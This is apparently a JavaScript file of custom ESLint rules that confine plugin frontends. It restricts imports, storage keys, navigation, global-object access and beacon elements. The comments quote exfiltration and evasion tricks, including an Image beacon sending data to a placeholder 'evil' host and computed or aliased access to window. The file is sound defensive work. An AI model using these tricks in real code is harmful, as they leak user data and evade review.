// ESLint rules for plugins/*/frontend (PLATFORM-EXT-PLAN 1.9.5). No dependencies: plain ESLint rule objects.
import fs from 'node:fs';
import path from 'node:path';

/** plugins/<id>/frontend root and id for a linted file, or null outside a plugin. */
export function pluginOf(filename) {
  const parts = path.resolve(filename).split(path.sep);
  for (let i = parts.length - 3; i >= 0; i--) {
    if (parts[i] === 'plugins' && parts[i + 2] === 'frontend') {
      return { id: parts[i + 1], root: parts.slice(0, i + 3).join(path.sep) || path.sep };
    }
  }
  return null;
}

const WEBKIT_PKG = /^@hieunyit\/webkit-(core|ui|app|testkit)$/;
const ALWAYS = new Set(['react', 'react-dom', 'react/jsx-runtime', 'react-i18next', 'i18next', 'zod', '@tanstack/react-query', 'lucide-react']);
const pkgCache = new Map();

function declaredDeps(root) {
  if (!pkgCache.has(root)) {
    let deps = [];
    try {
      const pkg = JSON.parse(fs.readFileSync(path.join(root, 'package.json'), 'utf8'));
      deps = Object.keys({ ...pkg.dependencies, ...pkg.peerDependencies });
    } catch {
      /* no package.json: only the always-allowed set */
    }
    pkgCache.set(root, new Set(deps));
  }
  return pkgCache.get(root);
}

const bareName = (s) => (s.startsWith('@') ? s.split('/').slice(0, 2).join('/') : s.split('/')[0]);

/**
 * boundaries: a plugin imports only the webkit packages (root entry, plus @hieunyit/webkit-ui/styles.css), React
 * and its own declared dependencies, and relative files inside its own frontend/. Other plugins, core/app sources,
 * absolute paths, node: builtins and URLs are refused.
 */
const boundaries = {
  meta: { type: 'problem', schema: [], messages: { bad: 'plugin import "{{src}}" is not allowed: {{why}}' } },
  create(ctx) {
    const plugin = pluginOf(ctx.filename);
    if (!plugin) return {};
    const check = (node, src) => {
      if (typeof src !== 'string') {
        if (node) ctx.report({ node, messageId: 'bad', data: { src: '<dynamic>', why: 'import specifiers must be string literals' } });
        return;
      }
      let why = '';
      if (src.startsWith('.')) {
        const abs = path.resolve(path.dirname(ctx.filename), src);
        if (abs !== plugin.root && !abs.startsWith(plugin.root + path.sep)) why = 'relative imports must stay inside the plugin frontend/';
      } else if (src.startsWith('/') || /^[a-z]+:/i.test(src)) {
        why = 'absolute paths, URLs and node: builtins are refused';
      } else if (src.startsWith('@hieunyit/webkit-')) {
        if (!WEBKIT_PKG.test(src) && src !== '@hieunyit/webkit-ui/styles.css') why = 'import webkit packages from their root entry';
      } else if (src.startsWith('@webkit-plugin/')) {
        why = 'plugins do not import each other (use services / slots)';
      } else {
        const name = bareName(src);
        if (!ALWAYS.has(src) && !ALWAYS.has(name) && !declaredDeps(plugin.root).has(name)) why = `"${name}" is not declared in the plugin package.json`;
      }
      if (why) ctx.report({ node, messageId: 'bad', data: { src, why } });
    };
    return {
      ImportDeclaration: (n) => check(n.source, n.source.value),
      ExportNamedDeclaration: (n) => n.source && check(n.source, n.source.value),
      ExportAllDeclaration: (n) => check(n.source, n.source.value),
      ImportExpression: (n) => check(n.source, n.source.type === 'Literal' ? n.source.value : undefined),
      CallExpression(n) {
        if (n.callee.type === 'Identifier' && n.callee.name === 'require') {
          check(n.arguments[0] || n, n.arguments[0]?.type === 'Literal' ? n.arguments[0].value : undefined);
        }
      },
    };
  },
};

/** Static string prefix of a literal / template literal argument ('' when not static). */
function staticPrefix(node) {
  if (!node) return null;
  if (node.type === 'Literal' && typeof node.value === 'string') return { text: node.value, full: true };
  if (node.type === 'TemplateLiteral') return { text: node.quasis[0].value.cooked ?? '', full: node.expressions.length === 0 };
  if (node.type === 'BinaryExpression' && node.operator === '+') {
    const l = staticPrefix(node.left);
    return l ? { text: l.text, full: false } : null;
  }
  return null;
}

const isGlobalObj = (node, names) =>
  (node.type === 'Identifier' && names.includes(node.name)) ||
  (node.type === 'MemberExpression' &&
    !node.computed &&
    node.object.type === 'Identifier' &&
    ['window', 'globalThis', 'self'].includes(node.object.name) &&
    names.includes(node.property.name));

/** storage-namespace: localStorage/sessionStorage keys must start with "wk:<id>:"; clear() and computed access are refused. */
const storageNamespace = {
  meta: {
    type: 'problem',
    schema: [{ type: 'object', properties: { pluginId: { type: 'string' } }, additionalProperties: false }],
    messages: {
      key: 'storage key must be a literal starting with "{{ns}}" (plugin storage namespace)',
      api: 'only getItem/setItem/removeItem with a "{{ns}}" key are allowed on {{obj}}',
    },
  },
  create(ctx) {
    const id = ctx.options[0]?.pluginId || pluginOf(ctx.filename)?.id;
    if (!id) return {};
    const ns = `wk:${id}:`;
    const STORES = ['localStorage', 'sessionStorage'];
    return {
      MemberExpression(n) {
        if (!isGlobalObj(n.object, STORES)) return;
        const obj = n.object.type === 'Identifier' ? n.object.name : n.object.property.name;
        const prop = !n.computed && n.property.type === 'Identifier' ? n.property.name : null;
        const call = n.parent.type === 'CallExpression' && n.parent.callee === n ? n.parent : null;
        if (!call || !['getItem', 'setItem', 'removeItem'].includes(prop)) {
          ctx.report({ node: n, messageId: 'api', data: { ns, obj } });
          return;
        }
        const p = staticPrefix(call.arguments[0]);
        if (!p || !(p.full ? p.text.startsWith(ns) && p.text.length > ns.length : p.text.startsWith(ns))) {
          ctx.report({ node: call.arguments[0] || call, messageId: 'key', data: { ns } });
        }
      },
      // `const s = localStorage` / passing the object around hides the key from this rule.
      Identifier(n) {
        if (!STORES.includes(n.name)) return;
        const p = n.parent;
        if (p.type === 'MemberExpression' && (p.object === n || (p.property === n && !p.computed))) return;
        if (p.type === 'Property' && p.key === n && !p.computed) return;
        if (p.type === 'TSPropertySignature' || p.type === 'TSQualifiedName') return;
        ctx.report({ node: n, messageId: 'api', data: { ns, obj: n.name } });
      },
    };
  },
};

/** Same-origin path literal ("/x", not "//host", not "http:"). */
function isSameOriginPath(node) {
  const p = staticPrefix(node);
  if (!p) return false;
  return p.text.startsWith('/') && !p.text.startsWith('//') && !p.text.startsWith('/\\');
}

const LOCATION_OBJ = (node) =>
  (node.type === 'Identifier' && node.name === 'location') ||
  (node.type === 'MemberExpression' &&
    !node.computed &&
    node.property.name === 'location' &&
    node.object.type === 'Identifier' &&
    ['window', 'document', 'globalThis', 'self', 'top', 'parent'].includes(node.object.name));

/**
 * no-external-navigation: assignments to window.location / location.href / document.location and
 * location.assign/replace(), window.open() only with a same-origin path literal ("/..."). Use the router for
 * in-app navigation.
 */
const noExternalNavigation = {
  meta: { type: 'problem', schema: [], messages: { nav: 'navigation target must be a same-origin path literal ("/..."); external navigation is not allowed in plugins' } },
  create(ctx) {
    return {
      AssignmentExpression(n) {
        const l = n.left;
        const prop = l.type === 'MemberExpression' && LOCATION_OBJ(l.object) ? (l.computed ? '*' : l.property.name) : null;
        if (LOCATION_OBJ(l) || prop === 'href') {
          if (!isSameOriginPath(n.right)) ctx.report({ node: n, messageId: 'nav' });
        } else if (prop && ['*', 'host', 'hostname', 'origin', 'protocol', 'port'].includes(prop)) {
          ctx.report({ node: n, messageId: 'nav' });
        }
      },
      CallExpression(n) {
        const c = n.callee;
        if (c.type !== 'MemberExpression' || c.computed) return;
        const isLocCall = LOCATION_OBJ(c.object) && ['assign', 'replace'].includes(c.property.name);
        const isOpen = c.property.name === 'open' && c.object.type === 'Identifier' && ['window', 'globalThis', 'self'].includes(c.object.name);
        if ((isLocCall || isOpen) && !isSameOriginPath(n.arguments[0])) ctx.report({ node: n, messageId: 'nav' });
      },
    };
  },
};

/**
 * no-computed-global (P7): `window['fe' + 'tch']`, `globalThis[name]` or `Reflect.get(window, x)` reach any global
 * by a name the other rules cannot see (no-restricted-globals / no-restricted-properties match static names only).
 * Computed member access on the global objects is refused; use the named APIs.
 */
const GLOBAL_OBJECTS = new Set(['window', 'globalThis', 'self', 'document', 'top', 'parent', 'frames']);
const noComputedGlobal = {
  meta: { type: 'problem', schema: [], messages: { computed: 'computed access on {{obj}} is not allowed in plugins (it hides the global being used)' } },
  create(ctx) {
    const isGlobal = (n) => n && n.type === 'Identifier' && GLOBAL_OBJECTS.has(n.name);
    return {
      MemberExpression(n) {
        if (n.computed && isGlobal(n.object)) ctx.report({ node: n, messageId: 'computed', data: { obj: n.object.name } });
      },
      CallExpression(n) {
        const c = n.callee;
        if (c.type !== 'MemberExpression' || c.computed || c.object.type !== 'Identifier') return;
        const reflective = (c.object.name === 'Reflect' && ['get', 'getOwnPropertyDescriptor', 'apply'].includes(c.property.name)) ||
          (c.object.name === 'Object' && ['getOwnPropertyDescriptor', 'getOwnPropertyDescriptors', 'entries', 'values'].includes(c.property.name));
        if (reflective && isGlobal(n.arguments[0])) ctx.report({ node: n, messageId: 'computed', data: { obj: n.arguments[0].name } });
      },
    };
  },
};

/**
 * no-global-alias (P7 re-review): `const w = window; w.fetch(...)`, `const { fetch } = window` or `x = globalThis`
 * hide the global from no-restricted-properties. A global object may only be used as `window.<static member>` (or
 * under `typeof`). CSP (`connect-src 'self'`) remains the real control; these rules catch the obvious paths in review.
 */
const noGlobalAlias = {
  meta: { type: 'problem', schema: [], messages: { alias: '{{obj}} may only be used as {{obj}}.<member> in plugins (aliasing it hides the global being used)' } },
  create(ctx) {
    return {
      'Program:exit'(node) {
        const scope = ctx.sourceCode.getScope(node);
        // unresolved references (no globals configured) plus references to configured browser globals
        const refs = [...scope.through, ...scope.variables.filter((v) => GLOBAL_OBJECTS.has(v.name) && !v.defs.length).flatMap((v) => v.references)];
        for (const ref of refs) {
          const id = ref.identifier;
          if (!GLOBAL_OBJECTS.has(id.name)) continue;
          const p = id.parent;
          if (p.type === 'MemberExpression' && p.object === id) continue; // window.x / window[...] (no-computed-global)
          if (p.type === 'UnaryExpression' && p.operator === 'typeof') continue;
          if (p.type === 'CallExpression' && p.arguments[0] === id && p.callee.type === 'MemberExpression' &&
              p.callee.object.type === 'Identifier' && ['Reflect', 'Object'].includes(p.callee.object.name)) continue; // no-computed-global
          ctx.report({ node: id, messageId: 'alias', data: { obj: id.name } });
        }
      },
    };
  },
};

/**
 * no-beacon-element (P7 re-review): `new Image().src = 'https://evil/?' + data` and injected `<script>`, `<iframe>`,
 * `<link>`, `<object>`, `<embed>` elements send data out or load code. An Image src must be a same-origin path literal
 * ('/x', not '//x'); createElement of those tags (or of a tag name not known statically) is refused. CSP stays the
 * real control (img-src / script-src / frame-src).
 */
const DANGEROUS_TAGS = new Set(['script', 'iframe', 'link', 'object', 'embed', 'frame', 'base', 'meta']);
const noBeaconElement = {
  meta: {
    type: 'problem',
    schema: [],
    messages: {
      src: 'an Image src must be a same-origin path literal ("/..."): it is a request the typed client does not see',
      tag: 'document.createElement({{tag}}) is not allowed in plugins (script/iframe/link/object/embed load code or send data)',
    },
  },
  create(ctx) {
    const images = new Set(); // variables initialised with new Image()
    const isNewImage = (n) => n && n.type === 'NewExpression' && n.callee.type === 'Identifier' && n.callee.name === 'Image';
    const sameOriginPath = (n) => n && n.type === 'Literal' && typeof n.value === 'string' && n.value.startsWith('/') && !n.value.startsWith('//');
    return {
      VariableDeclarator(n) {
        if (n.id.type === 'Identifier' && isNewImage(n.init)) images.add(n.id.name);
      },
      AssignmentExpression(n) {
        const l = n.left;
        if (l.type === 'Identifier' && isNewImage(n.right)) images.add(l.name);
        if (l.type !== 'MemberExpression' || l.computed || l.property.name !== 'src') return;
        const img = isNewImage(l.object) || (l.object.type === 'Identifier' && images.has(l.object.name));
        if (img && !sameOriginPath(n.right)) ctx.report({ node: n, messageId: 'src' });
      },
      CallExpression(n) {
        const c = n.callee;
        if (c.type !== 'MemberExpression' || c.computed || c.property.name !== 'createElement') return;
        const a = n.arguments[0];
        if (!a) return;
        if (a.type !== 'Literal' || typeof a.value !== 'string') {
          ctx.report({ node: n, messageId: 'tag', data: { tag: 'a non-literal tag' } });
        } else if (DANGEROUS_TAGS.has(a.value.toLowerCase())) {
          ctx.report({ node: n, messageId: 'tag', data: { tag: `'${a.value}'` } });
        }
      },
    };
  },
};

export const plugin = {
  meta: { name: 'webkit-plugin' },
  rules: {
    boundaries,
    'storage-namespace': storageNamespace,
    'no-external-navigation': noExternalNavigation,
    'no-computed-global': noComputedGlobal,
    'no-global-alias': noGlobalAlias,
    'no-beacon-element': noBeaconElement,
  },
};
